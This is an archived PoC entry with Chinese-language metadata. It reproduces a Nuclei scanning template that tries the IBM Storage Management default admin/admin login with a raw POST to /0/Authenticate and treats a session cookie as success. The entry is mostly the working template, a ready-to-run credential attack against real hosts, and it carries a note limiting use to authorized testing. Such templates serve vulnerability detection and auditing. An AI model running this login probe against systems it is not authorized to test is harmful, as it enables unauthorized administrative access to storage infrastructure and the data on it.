---
title: 'ibm-storage-default-login: IBM Storage Management Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: IBM Storage Management Default Login
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/ibm/ibm-storage-default-credential.yaml
biupoc_url: https://poc.biu.life/ti/n1HTiCh2VbnLETsDMIydZouSNCcaqQAY2oapOv1oWKDLd9bhgrU3lGA9SqvKbzFghBEYf52MnmJDdZamvvDlrUMpWTl4tQLqMFhS
references:
- https://www.scribd.com/document/750003702/nykaa
- https://nuclei-templates.com/vulnerability/dast/
- https://www.ibm.com/docs/en/scdm/2.2.27?topic=setup-access-default-credentials
- https://www.ibm.com/docs/en/storage-defender/base?topic=service-changing-default-admin-password
- https://sentrysoftware.com/docs/ibm-ds6000-ds8000-series/1.3.01/classic/configuring_ibm_ds6000_ds8000_storage_manager.htm
- https://www.ibm.com/docs/en/ds8000/10.0?topic=cli-logging-in-ds
- https://open-sez.me/default-passwords-ibm.html
- https://www.ibm.com/docs/en/scdm/2.3.0?topic=start-storage-defender-copy-data-management
---

# ibm-storage-default-login: IBM Storage Management Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/n1HTiCh2VbnLETsDMIydZouSNCcaqQAY2oapOv1oWKDLd9bhgrU3lGA9SqvKbzFghBEYf52MnmJDdZamvvDlrUMpWTl4tQLqMFhS) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：IBM Storage Management Default Login
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

IBM Storage Management default admin login credentials were discovered.

## PoC

```yaml
id: ibm-storage-default-login

info:
  name: IBM Storage Management Default Login
  author: madrobot
  severity: high
  description: IBM Storage Management default admin login credentials were discovered.
  reference:
    - https://www.ibm.com/docs/en/power-sys-solutions/0008-ESS?topic=5148-starting-elastic-storage-server-management-server-gui
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    max-request: 1
  tags: default-login,ibm,storage,vuln

http:
  - raw:
      - |
        POST /0/Authenticate HTTP/1.1
        Host: {{Hostname}}
        Origin: {{BaseURL}}
        Content-Type: application/x-www-form-urlencoded

        j_username={{username}}&j_password={{password}}&continue=&submit=submit+form

    payloads:
      username:
        - admin
      password:
        - admin
    attack: pitchfork

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "/0/Console"
          - "Property of IBM"
        condition: and
        part: body

      - type: word
        words:
          - "JSESSIONID"
        part: header

      - type: status
        status:
          - 200
# digest: 490a0046304402205e95943542878c670fbd2af86bd5682b531f7af799d39963a4ed2d1f29d67fca02206ab04dfcbabf464346f37ec8eb9815edad9e60d7ce429543eadf8e49f534afca:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_ibm-storage-default-login-ibm-storage-management-default-login.yaml`](../../pocs/2025/2025_ibm-storage-default-login-ibm-storage-management-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/ibm/ibm-storage-default-credential.yaml
- https://www.scribd.com/document/750003702/nykaa
- https://nuclei-templates.com/vulnerability/dast/
- https://www.ibm.com/docs/en/scdm/2.2.27?topic=setup-access-default-credentials
- https://www.ibm.com/docs/en/storage-defender/base?topic=service-changing-default-admin-password
- https://sentrysoftware.com/docs/ibm-ds6000-ds8000-series/1.3.01/classic/configuring_ibm_ds6000_ds8000_storage_manager.htm
- https://www.ibm.com/docs/en/ds8000/10.0?topic=cli-logging-in-ds
- https://open-sez.me/default-passwords-ibm.html
- https://www.ibm.com/docs/en/scdm/2.3.0?topic=start-storage-defender-copy-data-management
